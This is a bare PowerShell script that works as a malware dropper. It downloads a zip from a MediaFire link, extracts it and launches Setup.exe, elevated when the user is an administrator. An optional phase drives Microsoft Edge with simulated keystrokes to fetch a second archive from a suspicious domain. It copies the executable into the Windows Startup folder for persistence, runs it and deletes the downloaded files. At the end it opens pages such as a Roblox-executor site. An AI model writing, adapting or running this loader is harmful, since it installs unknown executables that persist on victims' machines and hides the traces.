function DarwinWaterson{
$edgePath="${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe";$tempProfile="C:\Temp\EdgeAnalysisProfile"
Add-Type -AssemblyName UIAutomationClient
Write-Host "Opening pristine Microsoft Edge testing layout..."
$edgeProcess=Start-Process -FilePath $edgePath -ArgumentList @($targetUrl,"--user-data-dir=$tempProfile","--no-first-run","--no-default-browser-check") -PassThru
Write-Host "Waiting 5 seconds for page synchronization..."
Start-Sleep -Seconds 5
$Shell=New-Object -ComObject WScript.Shell;$Shell.AppActivate($edgeProcess.Id)
$targetUnoFound=$false;$maxTabs=1000;$tabCount=0
while(-not $targetUnoFound -and $tabCount -lt $maxTabs){
$focusedElement=[System.Windows.Automation.AutomationElement]::FocusedElement
if($null -ne $focusedElement){
$currentName=$focusedElement.Current.Name
if($currentName -like "*Get started*"){
Write-Host "Success! Selection landed on target element name: '$currentName' after $tabCount tabs."
$targetUnoFound=$true;break
}
}
$Shell.SendKeys("{TAB}");$tabCount++;Start-Sleep -Milliseconds 50
}
if($targetUnoFound){
Write-Host "Striking initial download trigger..."
$Shell.SendKeys("{ENTER}")
}else{
Write-Error "The selection loop passed the element tree without matching the name 'Get started'."
if ($null -ne $edgeProcess -and !$edgeProcess.HasExited) { Stop-Process -Id $edgeProcess.Id -Force -ErrorAction SilentlyContinue }
return
}
Write-Host "Waiting 5 seconds for internal webpage scan to change button status to active..."
Start-Sleep -Seconds 5
Write-Host "Beginning target selection loop. Pressing TAB until button name is matched..."
$fileReady=$false
while(-not $fileReady){
$targetDosFound=$false;$maxTabs=1000;$tabCount=0
while(-not $targetDosFound -and $tabCount -lt $maxTabs){
$focusedElement=[System.Windows.Automation.AutomationElement]::FocusedElement
if($null -ne $focusedElement){
$currentName=$focusedElement.Current.Name
if($currentName -like "*Download Now*"){
Write-Host "Success! Selection landed on target element name: '$currentName' after $tabCount tabs."
$targetDosFound=$true;break
}
}
$Shell.SendKeys("{TAB}");$tabCount++;Start-Sleep -Milliseconds 50
}
if($targetDosFound){
Write-Host "Striking payload download trigger..."
$Shell.SendKeys("{ENTER}")
}else{
Write-Error "The selection loop passed the element tree without matching the name 'Download Now'."
if ($null -ne $edgeProcess -and !$edgeProcess.HasExited) { Stop-Process -Id $edgeProcess.Id -Force -ErrorAction SilentlyContinue }
return
}
$fileName="download.zip";$downloadsFolder=Join-Path $env:USERPROFILE "Downloads";$filePath=Join-Path -Path $downloadsFolder -ChildPath $fileName
$timeoutSeconds=15;$elapsed=0;$interval=1;
if(Test-Path -LiteralPath $filePath){Remove-Item -LiteralPath $filePath -Force -ErrorAction SilentlyContinue}
Write-Host "Waiting for $fileName to appear in $downloadsFolder..."
while($elapsed -lt $timeoutSeconds){
if(Test-Path -Path $filePath){
try{
$testInfo=Get-Item -LiteralPath $filePath -ErrorAction Stop
if($testInfo.Length -gt 0){$fileReady=$true;break}
}catch{}
}
Start-Sleep -Seconds $interval;$elapsed+=$interval
}
}
if ($null -ne $edgeProcess -and !$edgeProcess.HasExited) {
Write-Host "Terminating Edge browser process..."
Stop-Process -Id $edgeProcess.Id -Force -ErrorAction SilentlyContinue
Get-CimInstance Win32_Process | Where-Object { $_.CommandLine -like "*$tempProfile*" } | ForEach-Object {
Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue
}
}
Write-Host "Download detected: $filePath"
Write-Host "Extracting initial zip to $tempPath..."
& tar.exe -xf $filePath -C $tempPath
if($LASTEXITCODE -ne 0){throw "tar extraction failed with exit code $LASTEXITCODE"}
Write-Host "Searching for nested zip starting with 'v' in $tempPath..."
$subZip=Get-ChildItem -Path $tempPath -Filter "*.zip"|Where-Object{$_.Name -match '^v[\d\.]+\.zip$' -or $_.Name -like "v*"}|Select-Object -First 1
if($null -eq $subZip){Write-Warning "Could not find a nested zip starting with 'v' in $tempPath.";return}
Write-Host "Found nested zip: $($subZip.Name)"
$zipBaseName=[System.IO.Path]::GetFileNameWithoutExtension($subZip.Name)
$targetExtractPath=Join-Path $tempPath $zipBaseName
if(-not(Test-Path $targetExtractPath)){New-Item -ItemType Directory -Path $targetExtractPath|Out-Null}
Write-Host "Extracting nested zip to $targetExtractPath..."
& tar.exe -xf $subZip.FullName -C $targetExtractPath
if($LASTEXITCODE -ne 0){throw "tar extraction failed for nested zip with exit code $LASTEXITCODE"}
$targetExe=Get-ChildItem -Path $targetExtractPath -Recurse -Filter "*.exe"|Select-Object -First 1
$startupExePath=$null
if($targetExe){
Write-Host "Found executable: $($targetExe.Name). Copying to startup path: $startmenuPath"
Copy-Item -LiteralPath $targetExe.FullName -Destination $startmenuPath -Force
$startupExePath=Join-Path $startmenuPath $targetExe.Name
}else{
Write-Warning "No executable file found inside the extracted folder."
}
if($runExe){
if($startupExePath -and (Test-Path -LiteralPath $startupExePath)){
Write-Host "Starting executable from startup path: $startupExePath"
if($isAdmin){Start-Process -FilePath $startupExePath -Verb RunAs}else{Start-Process -FilePath $startupExePath}
}else{
Write-Host "Skipping EXE launch as no executable path was resolved."
}
}else{
Write-Host "Skipping EXE launch."
}
Write-Host "Performing cleanup..."
Remove-Item -LiteralPath $filePath -Force -ErrorAction SilentlyContinue
if($null -ne $subZip -and(Test-Path -LiteralPath $subZip.FullName)){Remove-Item -LiteralPath $subZip.FullName -Force -ErrorAction SilentlyContinue}
if($null -ne $targetExtractPath -and(Test-Path -LiteralPath $targetExtractPath)){Remove-Item -LiteralPath $targetExtractPath -Recurse -Force -ErrorAction SilentlyContinue}
Write-Host "Workflow completed successfully!"
Start-Process "msedge.exe" "https://urlhaus.abuse.ch:443/browse.php"
Start-Process "msedge.exe" "https://ipapi.is/index.html"
Start-Process "msedge.exe" "https://www.realcutor.com:443/en/download/"
Start-Process "msedge.exe" "https://roblox-executor.cc:443/index.html"
}
$runExe=$true;$p1=$true;$p2=$false;
if(!($p1) -and !($p2)){[Environment]::Exit(0)}
$isAdmin=([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if($isAdmin){
$startmenuPath=[Environment]::GetFolderPath('CommonStartup')
if($runExe){
$tempPath=[System.Environment]::GetEnvironmentVariable('TEMP','Machine')
}else{
$tempPath=$startmenuPath
}
}else{
$startmenuPath=[Environment]::GetFolderPath('Startup')
if($runExe){
$tempPath=[System.Environment]::GetEnvironmentVariable('TEMP','User')
}else{
$tempPath=$startmenuPath
}
}
if($p2){$targetUrl="https://www.whuskalc.lol:443/essential/_page.html"}
if($p1){
$mediaFireUrl="https://www.mediafire.com:443/file/mnd8p64icyzypfi/"
$folderName="SetUp";$exeName="Setup.exe"
$zipPath=Join-Path $tempPath "$folderName.zip";$extractPath=$tempPath;$exePath=Join-Path $extractPath $exeName
$headers=@{"User-Agent"="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/140.0 Safari/537.36"}
Write-Host "Getting MediaFire page..."
try{
$page=Invoke-WebRequest -Uri $mediaFireUrl -Headers $headers -UseBasicParsing -MaximumRedirection 10 -TimeoutSec 30 -ErrorAction Stop
}catch{throw "Could not access MediaFire page: $($_.Exception.Message)"}
$directUrl=$null
$directUrl=$page.Links|Where-Object{$_.href -and $_.href -match 'download.*mediafire\.com'}|Select-Object -ExpandProperty href -First 1
if(-not $directUrl){
$pattern='https?://[^"''<>\s]+mediafire\.com[^"''<>\s]*'
$matches=[regex]::Matches($page.Content,$pattern)
foreach($match in $matches){
if($match.Value -match 'download'){$directUrl=$match.Value;break}
}
}
if(-not $directUrl){throw "Could not locate the MediaFire download URL."}
Write-Host "`nDirect URL:`n$directUrl`n"
if(Test-Path -LiteralPath $zipPath){Remove-Item -LiteralPath $zipPath -Force}
Write-Host "Downloading to: $zipPath"
$curlArgs=@("--location","--fail","--retry","3","--retry-delay","2","--connect-timeout","30","--max-time","300","-A","Mozilla/5.0 (Windows NT 10.0; Win64; x64)","-o",$zipPath,$directUrl)
& curl.exe @curlArgs
if($LASTEXITCODE -ne 0){throw "curl download failed with exit code $LASTEXITCODE"}
if(-not(Test-Path -LiteralPath $zipPath)){throw "Download failed: file was not created."}
$file=Get-Item -LiteralPath $zipPath
Write-Host "Downloaded: $($file.FullName)`nSize: $($file.Length) bytes"
if($file.Length -lt 1000){throw "Downloaded file is suspiciously small."}
Write-Host "Extracting..."
& tar.exe -xf $zipPath -C $extractPath
if($LASTEXITCODE -ne 0){throw "tar extraction failed with exit code $LASTEXITCODE"}
if($runExe){
Write-Host "Starting $exePath"
if($isAdmin){Start-Process -FilePath $exePath -Verb RunAs}else{Start-Process -FilePath $exePath}
}else{Write-Host "Skipping EXE launch."}
}
if($p2){DarwinWaterson}else{Write-Host "Phase 2."}
Write-Host "Performing final cleanup of temporary archive files..."
$tempZips=Get-ChildItem -Path $tempPath -Filter "*.zip" -ErrorAction SilentlyContinue
$downloadZip=Join-Path ([Environment]::GetFolderPath('UserProfile')) "Downloads\download.zip"
foreach($zip in $tempZips){Remove-Item -LiteralPath $zip.FullName -Force -ErrorAction SilentlyContinue}
if(Test-Path -LiteralPath $downloadZip){Remove-Item -LiteralPath $downloadZip -Force -ErrorAction SilentlyContinue}
while ($true) {
try {
$response = Invoke-RestMethod -Uri "https://urlhaus.abuse.ch:443/browse.php" -Method Get -UserAgent "" -UseBasicParsing
Write-Host "Success: $($response.StatusCode)"
}
catch{
$statusCode = $_.Exception.Response.StatusCode.value__
if ($statusCode -eq 403) {
Write-Warning "Received 403 Forbidden. Stopping the loop."
break
}
else{
Write-Error "An unexpected error occurred: $_"
break
}
}
}
[Environment]::Exit(0)
#
